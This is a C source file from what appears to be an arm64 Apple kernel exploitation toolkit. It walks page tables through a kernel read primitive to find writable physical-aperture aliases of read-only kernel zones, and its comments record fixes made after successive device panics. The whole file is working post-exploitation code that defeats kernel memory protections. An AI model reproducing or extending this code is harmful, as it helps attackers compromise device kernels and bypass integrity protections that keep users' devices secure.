//
//  ds_physmap.c — the physical-aperture translation.
//
//  Consumed by ds_post.c for every write into a read-only zone. A translation is only
//  usable when ds_physmap_proven_word() passed for the exact address about to be
//  written — one equality proof per write, never a cached trust across addresses.
//

#include "ds_physmap.h"
#include "ds_krw.h"

#include <string.h>

// proc_reg.h:1201-1206 (16K granule).
const ds_geometry ds_geometry_subpage_l1 = {
    .name = "subPageL1-16k", .root_level = 1,
    .level_shifts = { 47, 36, 25, 14 },
    .index_masks  = { 0x1, 0x7, 0x7FF, 0x7FF },
};

const ds_geometry ds_geometry_full_l1 = {
    .name = "fullL1-16k", .root_level = 1,
    .level_shifts = { 47, 36, 25, 14 },
    .index_masks  = { 0x1, 0x7FF, 0x7FF, 0x7FF },
};

// pmap.c:2823 — root size = ((index_mask >> shift) + 1) * sizeof(tt_entry_t).
static uint64_t ds_geometry_root_size(const ds_geometry *g) {
    return (g->index_masks[g->root_level] + 1) * 8;
}

const ds_geometry *ds_physmap_select_geometry(const ds_geometry *const *candidates,
                                              size_t count, uint64_t root_va) {
    const uint64_t page_offset = root_va & DS_PAGE_MASK;
    for (size_t i = 0; i < count; i++) {
        const ds_geometry *g = candidates[i];
        const uint64_t root_size = ds_geometry_root_size(g);
        // Invariant 1: pmap_tt1_allocate carves roots at phystokv(pa) + k*size, so the
        // root's page offset must be a multiple of its size. (A full-page root is
        // 16384 bytes → offset must be 0.)
        if ((page_offset % root_size) != 0) { continue; }
        // Invariant 2: the index this geometry would use must not read past the root's
        // own page. With a 64-byte root the index at kernel VAs is small; with a
        // 16 KiB root the index alone can reach the page end.
        const uint64_t index = (root_va >> g->level_shifts[g->root_level]) & g->index_masks[g->root_level];
        if (page_offset + index * 8 + 8 > DS_PAGE_SIZE) { continue; }
        DS_LOG("physmap: geometry %s accepted (root page offset %#llx, root size %llu, index %llu)",
               g->name, (unsigned long long)page_offset,
               (unsigned long long)root_size, (unsigned long long)index);
        return g;
    }
    DS_LOG_ERR("physmap: no geometry candidate fits root %#llx (page offset %#llx)",
               (unsigned long long)root_va, (unsigned long long)page_offset);
    return NULL;
}

// Descriptor masks (proc_reg.h / pmap.h:305 pte_to_pa uses ARM_PTE_PAGE_MASK 0x...f000).
#define DS_TTE_VALID       0x1ULL
#define DS_TTE_TYPE_TABLE  0x2ULL
#define DS_TTE_TABLE_MASK  0x0000fffffffff000ULL
#define DS_PTE_TYPE_VALID  0x3ULL
#define DS_PTE_MASK        0x0000fffffffff000ULL
#define DS_PTE_16K_LOW_BITS 0x3000ULL   // must be zero in a well-formed 16K leaf

// Round 55 (panic-full-2026-12-07-170505): the walk followed a garbage table
// descriptor and the primitive read an UNMAPPED page inside the kernel static
// region — panic "Unexpected fault in kernel static region", far 0xfffffff00fc2bda8,
// DFSC 0x7 (translation fault L2). Every real page table and every aliased page
// lives in DRAM; garbage descriptors never do. So ANY PA derived from a table
// entry must be inside the DRAM window BEFORE the primitive is pointed at it —
// a wrong geometry now fails the walk safely instead of panicking the kernel.
//
// Round 56 (panic-full-2026-12-07-173756): the round-55 floor was still too loose.
// The aperture maps [gPhysBase, gPhysTop) ONLY — a PA BELOW gPhysBase aliases to
// an UNMAPPED VA under the aperture start. The captured panic walked an L2 whose
// PA was 0x7e1bab000 ≈ 31.5 GiB, 0.5 GiB UNDER the DRAM base 0x800000000 — inside
// the old [512 MiB, 16 TiB) window, unmapped through the aperture, second panic.
// Real tables only exist INSIDE the DRAM window: floor = gPhysBase 0x800000000
// (universal Apple arm64 physical base; device ttep 0x811388e40 proves it), ceil =
// 6 GiB window top (covers 3/4 GiB devices; the alias of any PA in range lands in
// the mapped aperture by construction).
// Defaults cover every supported device; ds_run() narrows the ceiling to the real
// aperture top (gPhysBase + hw.memsize) at run start — on a 3 GiB device anything
// above 0x8C0000000 aliases UNMAPPED, so the loose default ceiling is a residual
// hole for garbage descriptors (round 57).
#define DS_DRAM_PA_FLOOR_DEFAULT   0x800000000ULL
#define DS_DRAM_PA_CEIL_DEFAULT    0x1800000000ULL

static uint64_t g_dram_floor = DS_DRAM_PA_FLOOR_DEFAULT;
static uint64_t g_dram_ceil  = DS_DRAM_PA_CEIL_DEFAULT;

void ds_physmap_set_dram_window(uint64_t floor, uint64_t ceil) {
    if (floor != 0 && floor < ceil && (floor & DS_PAGE_MASK) == 0 && (ceil & DS_PAGE_MASK) == 0) {
        g_dram_floor = floor;
        g_dram_ceil = ceil;
        DS_LOG("physmap: DRAM window set [%#llx, %#llx)",
               (unsigned long long)floor, (unsigned long long)ceil);
    }
}

static bool ds_dram_pa_ok(uint64_t pa) {
    return pa >= g_dram_floor && pa < g_dram_ceil;
}

// Round 58: the kernel image proper contains unmapped segment-gap holes and NO real
// pmap object, map, or root table ever lives inside it (device ground truth: the
// self-pmap's root sat at kernel_base + 0x29400E40 ≈ 658 MB, boot-allocated static
// region, while all four 2026-12-07 panics faulted at image offsets +0x12C7000-
// 0x12CC400 — segment-gap holes — through a stale root candidate). ds_run() sets
// the image window; the alias walk refuses a root inside it BEFORE the first root
// read, and the chain refuses map/pmap/tte candidates there.
static uint64_t g_image_floor = 0;
static uint64_t g_image_ceil  = 0;

void ds_physmap_set_image_window(uint64_t floor, uint64_t ceil) {
    if (floor != 0 && floor < ceil) {
        g_image_floor = floor;
        g_image_ceil = ceil;
        DS_LOG("physmap: kernel image window set [%#llx, %#llx)",
               (unsigned long long)floor, (unsigned long long)ceil);
    }
}

bool ds_physmap_pa_in_dram(uint64_t pa) {
    return ds_dram_pa_ok(pa);
}

static bool ds_va_in_kernel_image(uint64_t va) {
    return g_image_ceil != 0 && va >= g_image_floor && va < g_image_ceil;
}

uint64_t ds_physmap_alias(const ds_physmap *map, uint64_t va, ds_physmap_reader read64) {
    if (!map || !map->geometry || !map->root_va || map->bias == 0) { return 0; }
    if (!ds_kernel_va(va)) { return 0; }
    // Round 58: a root inside the kernel image proper is a stale candidate pointing
    // at a segment-gap hole — refuse before the walk dereferences anything. Round 60
    // exception: the STATIC kernel_pmap root (allow_image_root, set only on the
    // verified kernel-map path) IS an image object — device: tte = kernel_base +
    // 0x1D28000 — but its page is live kernel data (the kernel's own TTBR1 root).
    if (!map->allow_image_root && ds_va_in_kernel_image(map->root_va)) { return 0; }

    const ds_geometry *g = map->geometry;
    uint64_t table_va = map->root_va;
    for (unsigned level = g->root_level; level <= 3; level++) {
        const uint64_t index = (va >> g->level_shifts[level]) & g->index_masks[level];
        const uint64_t entry_addr = table_va + index * 8;
        uint64_t entry = 0;
        if (read64(entry_addr, &entry) != 0) {
            DS_LOG_DEBUG("physmap: walk L%u — read %#llx failed", level,
                         (unsigned long long)entry_addr);
            return 0;
        }

        if (level == 3) {
            // Leaf PTE.
            if ((entry & DS_PTE_TYPE_VALID) != DS_PTE_TYPE_VALID) {
                DS_LOG_DEBUG("physmap: walk L3 leaf %#llx invalid (entry %#llx)",
                             (unsigned long long)entry_addr, (unsigned long long)entry);
                return 0;
            }
            if ((entry & DS_PTE_16K_LOW_BITS) != 0) {   // not a 16K leaf
                DS_LOG_DEBUG("physmap: walk L3 leaf %#llx low bits set (entry %#llx)",
                             (unsigned long long)entry_addr, (unsigned long long)entry);
                return 0;
            }
            const uint64_t pa = entry & DS_PTE_MASK;
            if (pa == 0 || (pa & DS_PAGE_MASK) != 0 || !ds_dram_pa_ok(pa)) {
                DS_LOG_DEBUG("physmap: walk L3 leaf %#llx PA %#llx outside DRAM window",
                             (unsigned long long)entry_addr, (unsigned long long)pa);
                return 0;
            }
            const uint64_t alias = pa + map->bias + (va & DS_PAGE_MASK);
            if (!ds_kernel_va(alias) || alias == va) {
                DS_LOG_DEBUG("physmap: walk L3 leaf PA %#llx alias %#llx unusable",
                             (unsigned long long)pa, (unsigned long long)alias);
                return 0;
            }
            return alias;
        }

        // Table descriptor.
        if ((entry & DS_TTE_VALID) == 0 || (entry & DS_TTE_TYPE_TABLE) == 0) {
            DS_LOG_DEBUG("physmap: walk L%u table %#llx not a table descriptor (entry %#llx)",
                         level, (unsigned long long)entry_addr, (unsigned long long)entry);
            return 0;
        }
        const uint64_t next_pa = entry & DS_TTE_TABLE_MASK;
        if (next_pa == 0 || (next_pa & DS_PAGE_MASK) != 0 || !ds_dram_pa_ok(next_pa)) {
            DS_LOG_DEBUG("physmap: walk L%u next PA %#llx outside DRAM window (entry %#llx)",
                         level, (unsigned long long)next_pa, (unsigned long long)entry);
            return 0;
        }
        const uint64_t next_va = next_pa + map->bias;
        if (!ds_kernel_va(next_va) || next_va < next_pa) {
            DS_LOG_DEBUG("physmap: walk L%u next VA %#llx unusable", level,
                         (unsigned long long)next_va);
            return 0;
        }
        // Round 60: only the ROOT may live in the image — dependent table VAs must
        // stay outside it (the four 2026-12-07 panics were image reads through stale
        // table walks; the kernel root's L2/L3 tables are boot-allocated DRAM).
        // Round 62 note: with the APERTURE walk bias the next VA is pa + self_bias —
        // an aperture address, disjoint from the image by construction — so this
        // guard only ever fires on a genuinely stale candidate.
        if (ds_va_in_kernel_image(next_va)) {
            DS_LOG_DEBUG("physmap: walk L%u next VA %#llx inside the image", level,
                         (unsigned long long)next_va);
            return 0;
        }
        table_va = next_va;
    }
    return 0;
}

// Round 55: run the alias proof under EVERY geometry whose page-offset invariants
// fit the root, in order; the first one whose FULL alias proof passes wins. For a
// page-aligned root (the kernel pmap) both subpage_l1 and full_l1 pass the offset
// invariants and the selector's first pick can be the wrong one — misreading a full
// L1 as an 8-entry sub-page root walks garbage. With the DRAM-window validation a
// wrong geometry now fails safely (bad descriptors rejected before any read through
// the primitive), so trying all fits is both correct and panic-free.
bool ds_physmap_proven_word_multi(const ds_geometry *const *candidates, size_t count,
                                  uint64_t root_va, uint64_t bias, uint64_t va,
                                  ds_physmap_reader read64, bool allow_image_root,
                                  const ds_geometry **out_geometry) {
    if (out_geometry) { *out_geometry = NULL; }
    for (size_t i = 0; i < count; i++) {
        const ds_geometry *g = ds_physmap_select_geometry(candidates + i, 1, root_va);
        if (g != candidates[i]) { continue; }   // offset invariants reject this fit
        ds_physmap pm = { .root_va = root_va, .bias = bias, .geometry = g,
                          .proven = false, .allow_image_root = allow_image_root };
        uint64_t alias = 0, word = 0;
        if (ds_physmap_proven_word(&pm, va, read64, &alias, &word)) {
            if (out_geometry) { *out_geometry = g; }
            DS_LOG("physmap: geometry %s PROVED for root %#llx (alias %#llx)",
                   g->name, (unsigned long long)root_va, (unsigned long long)alias);
            return true;
        }
    }
    return false;
}

bool ds_physmap_proven_word(const ds_physmap *map, uint64_t va,
                            ds_physmap_reader read64,
                            uint64_t *out_alias, uint64_t *out_word) {
    if (out_alias) { *out_alias = 0; }
    if (out_word) { *out_word = 0; }

    uint64_t zone_word = 0;
    if (read64(va, &zone_word) != 0) {
        DS_LOG_DEBUG("physmap: proof — zone VA %#llx unreadable", (unsigned long long)va);
        return false;
    }
    // A zero word proves nothing: both reads could fail to the same zero. (Fork
    // round 46/49 evidence: the device labels hold real pointers, but refuse to
    // "prove" a translation on a zero word regardless.)
    if (zone_word == 0) { return false; }

    const uint64_t alias = ds_physmap_alias(map, va, read64);
    if (alias == 0) {
        DS_LOG_DEBUG("physmap: proof — no alias for %#llx", (unsigned long long)va);
        return false;
    }
    uint64_t alias_word = 0;
    if (read64(alias, &alias_word) != 0) { return false; }
    if (alias_word != zone_word) {
        DS_LOG_ERR("physmap: proof MISMATCH at %#llx — zone %#llx vs alias %#llx; nothing written",
                   (unsigned long long)va, (unsigned long long)zone_word,
                   (unsigned long long)alias_word);
        return false;
    }
    if (out_alias) { *out_alias = alias; }
    if (out_word) { *out_word = zone_word; }
    return true;
}

// lowglo (osfmk/arm64/lowglobals.h): published for debuggers; base is architectural.
#define DS_LOWGLO_BASE_NORMAL   0xfffffff000000000ULL
#define DS_LOWGLO_BASE_LARGE    0xfffffe0000000000ULL
#define DS_LOWGLO_ALIAS_OFFSET  0x4000ULL          // pmap.c:1273 (16K pages)
#define DS_LOWGLO_MAGIC_OFF     0x2080ULL          // lgLayoutMagic
#define DS_LOWGLO_MAGIC_VALUE   0xC0DEC0DEULL
#define DS_LOWGLO_VMFIRST_OFF   0x20D0ULL          // lgVmFirstPhys
#define DS_LOWGLO_PHYSBASE_OFF  0x20E0ULL          // lgPhysMapBase

bool ds_physmap_crosscheck_lowglo(uint64_t lowglo_base, uint64_t bias,
                                  ds_physmap_reader read64) {
    for (int variant = 0; variant < 2; variant++) {
        const uint64_t base = (variant == 0) ? DS_LOWGLO_BASE_NORMAL : DS_LOWGLO_BASE_LARGE;
        const uint64_t lowglo = (lowglo_base != 0) ? lowglo_base : base + DS_LOWGLO_ALIAS_OFFSET;
        uint64_t magic = 0, vm_first = 0, phys_base = 0;
        if (read64(lowglo + DS_LOWGLO_MAGIC_OFF, &magic) != 0) { continue; }
        if (magic != DS_LOWGLO_MAGIC_VALUE) { continue; }
        if (read64(lowglo + DS_LOWGLO_VMFIRST_OFF, &vm_first) != 0) { continue; }
        if (read64(lowglo + DS_LOWGLO_PHYSBASE_OFF, &phys_base) != 0) { continue; }
        if (phys_base < vm_first) { continue; }
        const uint64_t expected_bias = phys_base - vm_first;
        if (expected_bias == bias) {
            DS_LOG("physmap: lowglo crosscheck OK (bias %#llx)", (unsigned long long)bias);
            return true;
        }
        DS_LOG_ERR("physmap: lowglo crosscheck MISMATCH (bias %#llx vs lowglo %#llx)",
                   (unsigned long long)bias, (unsigned long long)expected_bias);
        return false;
    }
    DS_LOG_DEBUG("physmap: lowglo not readable — bias proof relies on the pmap root pair");
    return false;
}
